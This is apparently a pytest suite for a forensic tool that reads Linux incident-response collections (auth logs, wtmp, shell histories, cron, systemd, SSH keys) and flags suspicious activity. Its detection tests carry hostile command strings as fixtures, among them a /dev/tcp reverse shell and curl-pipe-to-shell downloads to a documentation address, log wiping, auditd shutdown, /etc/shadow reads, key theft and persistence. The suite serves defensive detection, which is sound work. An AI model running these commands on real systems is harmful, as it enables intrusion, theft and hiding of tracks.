"""v3.0 item 3: Linux hosts from UAC collections. All lines are made up in the forms OpenSSH, sudo and shadow-utils write; addresses are documentation space."""

import base64
import gzip
import io
import struct
import tarfile
import time
import zipfile

import pytest
from fastapi.testclient import TestClient
from typer.testing import CliRunner

from afa.case_tools import case_find_indicator
from afa.cli import app
from afa.correlate import open_case
from afa.gui import create_app
from afa.linux import UTMP, lines, load, signs
from afa.providers import CaseOfflinePlanner
from afa.report import render_case_html

CASE = "examples/sample-case"
DB = "192.0.2.12"                                   # DB-02 in the sample case, compromised at 09:30
OUT = "203.0.113.45"


def iso(t, msg, proc="sshd[812]", host="app-01"):
    return f"2026-05-02T{t}:00.123456+00:00 {host} {proc}: {msg}"


def old(t, msg, day="May  2", proc="sshd[812]"):
    return f"{day} {t}:00 app-01 {proc}: {msg}"


def ok(user="deploy", ip=OUT, how="password"):
    return f"Accepted {how} for {user} from {ip} port 40022 ssh2"


def bad(user="invalid user admin", ip=OUT):
    return f"Failed password for {user} from {ip} port 40022 ssh2"


def utmp(kind=7, user="deploy", host=OUT, line="pts/0", sec=1777716000, addr=b"\0" * 16):
    return UTMP.pack(kind, 1, line.encode(), b"0", user.encode(), host.encode(), 0, 0, 0, sec, 0, *struct.unpack("<4I", addr))


def archive(tmp_path, files, name="uac-app-01-linux-20260502120000.tar.gz", root="[root]/"):
    p = tmp_path / name
    with tarfile.open(p, "w:gz") as t:
        for n, data in files.items():
            data = data if isinstance(data, bytes) else data.encode()
            i = tarfile.TarInfo(root + n)
            i.size = len(data)
            t.addfile(i, io.BytesIO(data))
    return p


def one(tmp_path, zone="", year="", **kw):
    return load(archive(tmp_path, kw.pop("files"), **kw), zone, year)[0]


def kinds(h):
    return [x["kind"] for x in h["leads"]]


class TestReading:
    @pytest.mark.parametrize("name", ["var/log/auth.log", "var/log/secure", "var/log/auth.log.1", "var/log/secure-20260502"])
    def test_logins_with_their_line_and_time(self, tmp_path, name):
        h = one(tmp_path, files={name: iso("09:40", "session opened") + "\n" + iso("09:41", ok()) + "\n" + iso("09:42", bad())})
        assert [(x["user"], x["ip"], x["first"], x["source"]) for x in h["logins"]] == [("deploy", OUT, "2026-05-02T09:41:00Z", f"/{name} line 2")]
        assert h["rejected"][0]["count"] == 1 and h["host"] == "app-01" and h["files"][0]["sha256"] and not h["findings"]

    def test_the_three_shapes_a_collection_comes_in(self, tmp_path):
        text = iso("09:41", ok())
        archive(tmp_path, {"var/log/auth.log": text})
        with zipfile.ZipFile(tmp_path / "uac-app-02-linux-20260502120000.zip", "w") as z:
            z.writestr("[root]/var/log/auth.log", text)
        d = tmp_path / "app-03" / "var" / "log"
        d.mkdir(parents=True)
        (d / "auth.log.2.gz").write_bytes(gzip.compress(text.encode()))
        hosts = load(tmp_path)
        assert sorted(h["host"] for h in hosts) == ["app-01", "app-02", "app-03"] and all(h["logins"] for h in hosts)

    def test_a_line_without_a_year_is_not_a_time_until_the_operator_gives_it(self, tmp_path):
        files = {"var/log/auth.log": old("23:59", ok(), "Dec 31") + "\n" + old("00:01", ok("root"), "Jan  1"), "etc/timezone": "America/Chicago\n"}
        h = one(tmp_path, files=files)
        assert not h["reach"] and all("as written" in x["first"] for x in h["logins"]) and any("--linux-year" in n for n in h["notes"])
        h = one(tmp_path, files=files, year="2025")
        assert sorted(x["first"] for x in h["logins"]) == ["2026-01-01T05:59:00Z", "2026-01-01T06:01:00Z"]
        assert any("the zone America/Chicago, set on the host itself" in n for n in h["notes"])

    def test_without_a_zone_nothing_is_guessed(self, tmp_path):
        h = one(tmp_path, files={"var/log/auth.log": old("09:00", ok())}, year="2026")
        assert not h["reach"] and any("--linux-zone" in n for n in h["notes"])
        assert one(tmp_path, files={"var/log/auth.log": old("09:00", ok())}, year="2026", zone="-06:00")["logins"][0]["first"] == "2026-05-02T15:00:00Z"

    def test_sessions_from_wtmp_and_btmp(self, tmp_path):
        h = one(tmp_path, files={"var/log/wtmp": utmp(2, "reboot", "") + utmp() + utmp(8, ""), "var/log/btmp": utmp(6, "root", "", addr=bytes([198, 51, 100, 7]) + b"\0" * 12)})
        assert [(x["user"], x["ip"], x["first"]) for x in h["logins"]] == [("deploy", OUT, "2026-05-02T10:00:00Z")] and h["rejected"][0]["ip"] == "198.51.100.7"

    def test_another_layout_of_wtmp_is_said_and_not_decoded(self, tmp_path):
        h = one(tmp_path, files={"var/log/wtmp": b"\x07" * 400})
        assert not h["logins"] and any("not in the layout" in n for n in h["notes"]) and any("not in the layout" in n for n in one(tmp_path, files={"var/log/wtmp": b"\x07" * 1200})["notes"])

    def test_histories_with_and_without_times(self, tmp_path):
        h = one(tmp_path, files={"root/.bash_history": "ls\n#1777716000\nhistory -c\n", "home/deploy/.zsh_history": ": 1777716060:0;unset HISTFILE\n"})
        assert [(c["ts"], c["user"]) for c in h["commands"]] == [("2026-05-02T10:00:00Z", "root"), ("2026-05-02T10:01:00Z", "deploy")] and h["command_count"] == 3

    def test_a_typed_name_cannot_pass_for_another_address_or_user(self, tmp_path):
        h = one(tmp_path, files={"var/log/auth.log": "\n".join([iso("09:41", f"Failed password for invalid user root from 192.0.2.99 port 1 ssh2 from {OUT} port 40022 ssh2"),
                                                               iso("09:42", f"Invalid user Accepted password for root from 192.0.2.99 port 1 ssh2 from {OUT} port 2"),
                                                               "typed " + iso("09:43", ok()), iso("09:44", ok(), proc="myapp[1]")])})
        assert not h["logins"] and [x["ip"] for x in h["rejected"]] == [OUT]

    def test_a_link_a_huge_file_and_a_broken_archive(self, tmp_path):
        import random
        noise = random.Random(1).randbytes(60000)
        p = archive(tmp_path, {"var/log/auth.log": iso("09:41", ok()), "etc/cron.d/z": noise})
        p.write_bytes(p.read_bytes()[:-20000])
        h = load(p)[0]
        assert any("could not be read to its end" in n for n in h["notes"]) and h["logins"]              # what came before it is kept
        d = tmp_path / "h" / "var" / "log"
        d.mkdir(parents=True)
        (d / "auth.log").symlink_to("/etc/passwd")
        h = load(tmp_path / "h")[0]
        assert not h["files"] and any("not a clean result" in n for n in h["notes"])
        assert not one(tmp_path, files={"../../etc/passwd": "x"})["files"]

    def test_what_was_not_collected_is_named(self, tmp_path):
        note = " ".join(one(tmp_path, files={"var/log/auth.log": iso("09:41", ok())})["notes"])
        assert "Not in the collection: wtmp, a shell history, a cron table" in note


    @pytest.mark.parametrize("tail, what", [
        (": ED25519-CERT SHA256:" + "a" * 43 + " ID bob (serial 0) CA ED25519 SHA256:" + "b" * 43, "logins"), (": bob@EXAMPLE.COM", "logins"), (": RSA MD5:" + ":".join(["aa"] * 16), "logins"), ("", "logins")])
    def test_every_ending_of_an_accepted_login(self, tmp_path, tail, what):
        assert one(tmp_path, files={"var/log/auth.log": iso("09:41", ok(how="publickey") + tail)})[what][0]["ip"] == OUT

    def test_repeated_messages_are_counted_and_unknown_forms_said(self, tmp_path):
        h = one(tmp_path, files={"var/log/auth.log": "\n".join([iso("09:41", f"message repeated 40 times: [ {bad()}]"), iso("09:42", "Accepted password for x from somewhere")])})
        assert h["rejected"][0]["count"] == 40 and any("1 line(s) about a login" in n for n in h["notes"])

    def test_an_address_of_version_6_and_a_host_name(self, tmp_path):
        v6 = bytes.fromhex("20010db8000000000000000000000001")
        h = one(tmp_path, files={"var/log/wtmp": utmp(host="gw.example.org", addr=v6) + utmp(user="x", host="gw.example.org") + b"\0" * 100})
        assert {(x["ip"], "gw.example.org" in x["how"]) for x in h["logins"]} == {("2001:db8::1", True), ("", True)}
        assert "address not recorded" in " ".join(lines(h)) and any("in the middle of a record" in n for n in h["notes"])

    def test_names_in_the_archive_cannot_forge_a_line(self, tmp_path):
        h = one(tmp_path, files={"etc/cron.d/\x1b[2Jx": "* * * * * root /tmp/a\n", "etc/cron.d/a\n! forged": "* * * * * root /tmp/b\n"})
        assert len(h["leads"]) == 2 and not any(c in x for x in lines(h) for c in "\x1b\n")

    def test_a_file_name_or_a_long_history_does_not_stall(self, tmp_path):
        began = time.monotonic()
        h = one(tmp_path, files={"var/log/auth.log" + "-" * 80 + "!": "x", "root/.bash_history": "ls\n" * 300_000})
        assert time.monotonic() - began < 12 and h["command_count"] == 300_000

    def test_what_is_there_and_not_read_is_named(self, tmp_path):
        note = " ".join(one(tmp_path, files={"etc/sudoers.d/x": "x", "var/log/journal/1/system.journal": "x", "etc/crontab": "\n"})["notes"])
        assert "not read here: /etc/sudoers.d, /var/log/journal" in note

    def test_an_hour_that_comes_twice_is_said(self, tmp_path):
        h = one(tmp_path, files={"var/log/auth.log": old("01:30", ok(), "Nov  1")}, zone="America/Chicago", year="2026")
        assert any("change of clocks" in n for n in h["notes"])
        h = one(tmp_path, files={"var/log/auth.log": old("02:30", ok(), "Mar  8")}, zone="America/Chicago", year="2026")
        assert any("change of clocks" in n for n in h["notes"])


class TestLeads:
    @pytest.mark.parametrize("cmd, sign", [
        ("bash -i >& /dev/tcp/203.0.113.45/443 0>&1", "remote shell"), ("curl -fsSL http://203.0.113.45/a.sh | bash", "download and run"), ("bash <(curl -s http://203.0.113.45/a)", "download and run"),
        ("echo aGk= | base64 -d | sh", "hidden code"), ("nohup /tmp/.x/kworker &", "odd place"), ("cd / && /dev/shm/a", "odd place"), ("history -c", "tracks"), ("export HISTFILE=/dev/null", "tracks"),
        ("rm -f /var/log/auth.log", "tracks"), ("systemctl stop auditd", "watchers off"), ("setenforce 0", "watchers off"), ("cat /etc/shadow", "credentials"), ("cp ~/.ssh/id_rsa /tmp/", "credentials"),
        ("echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys", "keeps access"), ("chmod u+s /bin/bash", "keeps access"), ("rclone copy /srv r:x", "moves data"), ("scp a.tgz x@203.0.113.45:/", "moves data"),
        ("virsh destroy db1", "stops servers"), ("/bin/sh -c '/tmp/x'", "odd place"), ("sudo -u root /tmp/x", "odd place"), ("sh -x /tmp/a", "odd place"), ("X=1 /tmp/x", "odd place"), ("source <(curl x)", "download and run"),
        ("echo a|base64 -di|sh", "hidden code"), ("sudo rm -rf /var/log", "tracks"), ("sudo sh -c '> /var/log/auth.log'", "tracks"), ("cp /dev/null /var/log/auth.log", "tracks"), ("echo k >> .ssh/authorized_keys", "keeps access"),
        ("useradd -ou 0 x", "keeps access"), ("LD_PRELOAD=/tmp/x.so ls", "odd place"), ("cd /tmp && wget http://203.0.113.4/x && chmod +x x && ./x", "odd place"), ("chmod +s /bin/bash", "keeps access"), ("chmod 04755 /tmp/x", "keeps access"), ("curl x | sudo -E bash -", "download and run"),
        ("wget -qO- x | /usr/bin/env bash", "download and run"), (":> /var/log/wtmp", "tracks"), ("echo > ~/.bash_history", "tracks"), ("sed -i /10.0/d /var/log/auth.log", "tracks"), ("cd /tmp; ./x", "odd place"),
        ("timeout 9 /tmp/x", "odd place"), ("env X=1 /tmp/x", "odd place"), ("crontab /tmp/c", "keeps access"), ("apt remove auditd", "watchers off"), ("usermod -aG sudo bob", "keeps access"),
        ("python3 -c 'import socket,subprocess,os;s=socket.socket()'", "remote shell"), ("x" * 5000 + "; history -c", "tracks"), ("curl http://x/a \\\n | bash", "download and run")])
    def test_what_stands_out(self, tmp_path, cmd, sign):
        h = one(tmp_path, files={"root/.bash_history": cmd + "\n"})
        assert sign in kinds(h) and all(x["level"] == "lead" and not x["technique"] and x["needs"] for x in h["leads"]) and h["leads"][0]["evidence"]

    @pytest.mark.parametrize("cmd", ["ls -la /tmp", "cat /var/log/syslog", "curl -O https://example.org/a.tgz", "apt update", "systemctl restart nginx", "systemctl status auditd", "history", "history | grep x", "cat /etc/passwd",
                                     "cp a.conf /tmp/", "base64 -d a.b64 > a", "ssh-keygen -t ed25519", "chmod 755 a.sh", "chmod 0644 x", "tar czf /tmp/a.tgz /srv", "vi /var/log/app.log", "docker ps", "nc -zv db 5432", "less ~/.ssh/id_rsa.pub", "tail -f /var/log/auth.log", "curl -s http://localhost/x | python3 -m json.tool", "curl -f http://localhost/health", "awk '$3>999' /etc/passwd", "cp /etc/passwd /backup/",
                                     "ls 2>/dev/null /etc/cron.d", "git fetch origin | perl -ne print", "crontab -l", "crontab -e", "chmod 0755 /usr/local/bin/x", "chmod 1777 /tmp", "docker rm web", "echo hi > /tmp/a", "nc -vzc h 1", "fn=\"$(mktemp /tmp/testwriteable.XXXX)\" || exit 1", "cd /tmp && tar xf a.tgz && cd a && ./configure", "cp .bashrc /etc/passwd.bak", "rsync -av --exclude=a: b c"])
    def test_everyday_commands_are_quiet(self, cmd):
        assert not signs(cmd)

    def test_a_clean_host_has_no_lead_and_says_what_was_read(self, tmp_path):
        h = one(tmp_path, files={"root/.bash_history": "apt update\n", "etc/crontab": "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n", "var/log/auth.log": iso("09:41", ok()),
                                 "lib/systemd/system/ssh.service": "[Service]\nExecStart=/usr/sbin/sshd -D $SSHD_OPTS\n", "etc/passwd": "root:x:0:0:root:/root:/bin/bash\ndeploy:x:1000:1000::/home/deploy:/bin/bash\n"})
        assert not h["leads"] and "1 command(s) and 2 entries of cron tables and units were read; none of the acts" in " ".join(lines(h))

    def test_what_runs_by_itself(self, tmp_path):
        h = one(tmp_path, files={"var/spool/cron/crontabs/www-data": "*/5 * * * * curl -s http://203.0.113.45/x | sh\n", "etc/systemd/system/upd.service": "[Service]\nExecStart=-/var/tmp/.u/upd\n", "etc/ld.so.preload": "/usr/lib/libx.so\n",
                                 "etc/passwd": "root:x:0:0::/root:/bin/bash\ntoor:x:0:0::/root:/bin/sh\n"})
        assert kinds(h) == ["library forced into every program", "full rights", "runs by itself", "runs by itself"]
        assert "/var/spool/cron/crontabs/www-data line 1" in " ".join(e for x in h["leads"] for e in x["evidence"])

    def test_the_user_column_a_quote_a_folder_and_a_continued_line_hide_nothing(self, tmp_path):
        files = {"etc/cron.d/a": "* * * * * root /tmp/.x/evil\n", "etc/crontab": "0~59 * * * * root /tmp/b\n", "etc/anacrontab": "1 5 job /tmp/c\n", "etc/cron.hourly/d": "#!/bin/sh\n/tmp/d\n",
                 "etc/systemd/system/e.service": 'ExecStart="/tmp/e"\n', "etc/systemd/system/f.service.d/o.conf": "ExecStart=/bin/sh -c \\\n '/tmp/f'\nExecCondition=/tmp/g\n"}
        assert len(one(tmp_path, files=files)["leads"]) >= 6

    def test_a_backslash_never_hides_the_next_entry(self, tmp_path):
        run = "curl http://203.0.113.4/a | sh"
        files = {"etc/cron.d/a": f"# backup \\\n* * * * * root {run}\n", "etc/cron.d/b": f"0 0 * * * root echo \\\n* * * * * root {run}\n", "etc/rc.local": f"# x \\\n{run}\n", "root/.bash_history": f"echo a \\\\\n{run}\n"}
        assert kinds(one(tmp_path, files=files)) == ["download and run"] + ["runs by itself"] * 3

    def test_a_flood_does_not_hide_the_login_that_worked(self, tmp_path):
        rows = [iso("09:00", bad(ip=f"198.51.{i // 250 % 250}.{i % 250}").replace("port 40022", f"port {i % 60000}")) for i in range(3000)] + [iso("09:01", bad())] * 500 + [iso("09:30", ok("root"))]
        with pytest.MonkeyPatch.context() as mp:
            mp.setattr("afa.linux.MAX_ROWS", 100)
            h = one(tmp_path, files={"var/log/auth.log": "\n".join(rows)})
        assert h["logins"][0]["user"] == "root" and any("Every accepted login was" in n for n in h["notes"]) and h["reach"]["/var/log/auth.log"][1] == "2026-05-02T09:30:00Z"
        assert "after 500 rejected logins" in " ".join(lines(one(tmp_path, files={"var/log/auth.log": "\n".join(rows)})))

    def test_long_histories_lines_and_name_records_have_a_limit_that_is_said(self, tmp_path):
        h = one(tmp_path, files={"root/.bash_history": "history -c\n" * 6000 + "x" * 70000 + "; history -c\n"})
        assert h["command_count"] == 6001 and any("1,000 more commands" in n for n in h["notes"]) and any("Only the start of those was read" in n for n in h["notes"])
        p = tmp_path / "bomb.tar.gz"
        with gzip.open(p, "wb") as f:
            i = tarfile.TarInfo("x")
            i.type, i.size = tarfile.XHDTYPE, 40 << 20
            f.write(i.tobuf(tarfile.USTAR_FORMAT) + b"\0" * (40 << 20))
        assert any("could not be read to its end" in n for n in load(p)[0]["notes"])

    def test_a_key_that_starts_a_command_and_one_hidden_in_an_option(self, tmp_path):
        a, b = (base64.b64encode(b"\0\0\0\x0bssh-ed25519" + c * 40).decode() for c in (b"a", b"b"))
        h = one(tmp_path, files={"root/.ssh/authorized_keys": f'command="/tmp/x ssh-ed25519 {a} ",no-pty ssh-ed25519 {b}\n'})
        plain = one(tmp_path, files={"root/.ssh/authorized_keys": f"ssh-ed25519 {b}\n"})
        assert h["keys"][0]["key"] == plain["keys"][0]["key"] and h["keys"][0]["options"] == ["command", "no-pty"] and kinds(h) == ["runs by itself"]

    def test_the_same_rejected_login_in_two_logs_counts_once(self, tmp_path):
        sec = 1777712400
        files = {"var/log/auth.log": "\n".join([iso("09:00", bad()) for _ in range(6)] + [iso("10:30", ok())]), "var/log/btmp": b"".join(utmp(6, "Hunter2pw", sec=sec) for _ in range(6)), "var/log/wtmp": utmp(sec=sec + 6000)}
        h = one(tmp_path, files=files)
        assert "guessed login" not in kinds(h) and "Hunter2pw" not in str(h)
        files["var/log/auth.log"] = "\n".join([iso("09:00", bad()) for _ in range(12)] + [iso("10:30", ok())])
        assert kinds(one(tmp_path, files=files)).count("guessed login") == 1

    def test_sudo_refused_and_a_folder_that_imitates_its_fields(self, tmp_path):
        h = one(tmp_path, files={"var/log/auth.log": "\n".join([iso("09:55", "bob : command not allowed ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/systemctl stop auditd", "sudo"),
                                                               iso("09:56", "bob : PWD=/tmp/a ; USER=nobody ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow", "sudo")])})
        text = " ".join(lines(h))
        assert "sudo refused it" in text and [c["how"] for c in h["commands"]][-1] == "sudo, as which account is not certain" and "credentials" in kinds(h)

    def test_a_packages_own_account_is_a_fact(self, tmp_path):
        h = one(tmp_path, files={"var/log/auth.log": iso("09:50", "new user: name=nginx, UID=998, GID=998, home=/x, shell=/sbin/nologin", "useradd[9]")})
        assert not h["leads"] and "as packages do" in h["changes"][0]["text"]

    def test_a_login_after_many_rejected_ones(self, tmp_path):
        rows = [iso("09:00", bad()) for _ in range(12)] + [iso("09:30", ok())]
        assert "guessed login" in kinds(one(tmp_path, files={"var/log/auth.log": "\n".join(rows)}))
        assert "guessed login" not in kinds(one(tmp_path, files={"var/log/auth.log": "\n".join(rows[-1:] + [iso("10:00", bad()) for _ in range(12)])}))       # they came after

    def test_accounts_groups_and_keys(self, tmp_path):
        key = base64.b64encode(b"\0\0\0\x0bssh-ed25519" + b"k" * 40).decode()
        h = one(tmp_path, files={"var/log/auth.log": "\n".join([iso("09:50", "new user: name=svc2, UID=1002, GID=1002, home=/home/svc2, shell=/bin/bash, from=/dev/pts/0", "useradd[9]"), iso("09:51", "add 'svc2' to group 'sudo'", "usermod[9]")]),
                                 "root/.ssh/authorized_keys": f"# c\nssh-ed25519 {key} someone@laptop\n"})
        assert "account svc2 was created (UID 1002)" in " ".join(h["leads"][0]["evidence"]) and h["keys"][0]["key"].startswith("ssh-ed25519 SHA256:") and "someone@laptop" not in str(h)

    def test_sudo_commands_carry_their_time_and_who_ran_them(self, tmp_path):
        h = one(tmp_path, files={"var/log/auth.log": iso("09:55", "  deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/systemctl stop auditd", "sudo")})
        assert h["leads"][0]["ts"] == "2026-05-02T09:55:00Z" and h["commands"][0]["how"] == "sudo as root"

    @pytest.mark.parametrize("cmd", ["curl -u admin:Hunter2pw http://203.0.113.45/a | sh", "sshpass -p Hunter2pw scp a root@203.0.113.45:/", "mysqldump -pHunter2pw db > /tmp/a; history -c", "echo Hunter2pw | passwd --stdin x; history -c", "redis-cli -a Hunter2pw; history -c", "xfreerdp /p:Hunter2pw /v:x; history -c", "echo Hunter2pw | sudo -S /tmp/x",
                                     "scp a u:Hunter2pw@h:/", "curl -F t=Hunter2pw x", "curl https://hooks.example.com/services/Hunter2pw | sh", "/tmp/x Hunter2pw", "Hunter2pw; history -c", "curl https://u:Hunter2pw@example.com/a | sh", "echo '$Hunter2pw' | sudo -S /tmp/x", "/tmp/x /Hunter2pw", "curl https://Hunter2pw/x | sh"])
    def test_no_secret_is_shown(self, tmp_path, cmd):
        h = one(tmp_path, files={"root/.bash_history": cmd + "\n"})
        assert any("Hunter2pw" in text for _, text, _, _ in h["records"])                         # it is searched whole
        case = open_case([], linux=[h])                                                           # and shown masked wherever it is found
        found = case_find_indicator(case, "Hunter2pw")
        assert found["items"] and "Hunter2pw" not in str(found["items"]) + str(found["by_host"]) + str(case.campaign)
        h.pop("records")
        assert h["leads"] and "Hunter2pw" not in str(h)

    def test_hostile_lines_do_not_stall(self):
        began = time.monotonic()
        for text in ("curl " * 800, "nc " + "-" * 4000, "> /var/log/" * 400, "base64 -d " * 400, "a : " + "TTY=" * 1000, "chmod " + "7" * 4000, "/tmp/" * 800, " " * 4000, "cat " + "x" * 3990, "sudo " * 800):
            signs(text)
        assert time.monotonic() - began < 2


class TestAcrossTheTool:
    def files(self):
        return {"var/log/auth.log": iso("09:45", ok("svc_backup", DB)), "root/.bash_history": "#1777716000\ncurl http://203.0.113.45/a | sh\n"}

    def test_a_login_from_a_compromised_case_host_stands_beside_the_path(self, tmp_path):
        p = archive(tmp_path, self.files())
        plain, case = open_case(CASE), open_case(CASE, linux=load(p))
        x = case.campaign["linux"]["hosts"][0]["logins"][0]
        assert "DB-02, compromised from" in x["from"][0] and "the Linux host's own clock" in x["from"][0]
        assert case.campaign["pivot_chain"] == plain.campaign["pivot_chain"] and case.campaign["entry_host"] == plain.campaign["entry_host"] and case.campaign["confidence"] == plain.campaign["confidence"]

    def test_questions_report_console_and_command_line(self, tmp_path, monkeypatch):
        p = archive(tmp_path, self.files())
        case = open_case(CASE, linux=load(p))
        a = CaseOfflinePlanner().investigate("What happened on the Linux hosts?", case)
        assert [c.name for c in a.tool_calls] == ["case_linux"] and "downloads something and runs it at once" in a.text
        assert "not a clean result" in CaseOfflinePlanner().investigate("What happened on the Linux hosts?", open_case(CASE)).text
        page = render_case_html(case.campaign)
        assert "<h2>Linux hosts</h2>" in page and "<h2>ESXi hosts</h2>" not in page
        body = TestClient(create_app({"packages": CASE, "linux": load(p)})).get("/api/campaign").json()
        assert "app-01" in str(body)
        run = CliRunner().invoke
        out = run(app, ["linux", str(p), "--commands"])
        assert out.exit_code == 0 and "app-01" in out.output and "Root can change every one of these files" in out.output
        assert run(app, ["linux", str(tmp_path / "none")]).exit_code == 1 and run(app, ["linux", str(p), "--linux-zone", "Nowhere/X"]).exit_code == 1
        assert run(app, ["case", "--packages", CASE, "--linux", str(p)]).exit_code == 0
        served = []
        monkeypatch.setattr("afa.gui.serve", lambda evidence, *a, **k: served.append(evidence))
        assert run(app, ["gui", "--linux", str(p)]).exit_code == 0 and served[0]["linux"]             # Linux servers alone open as a case
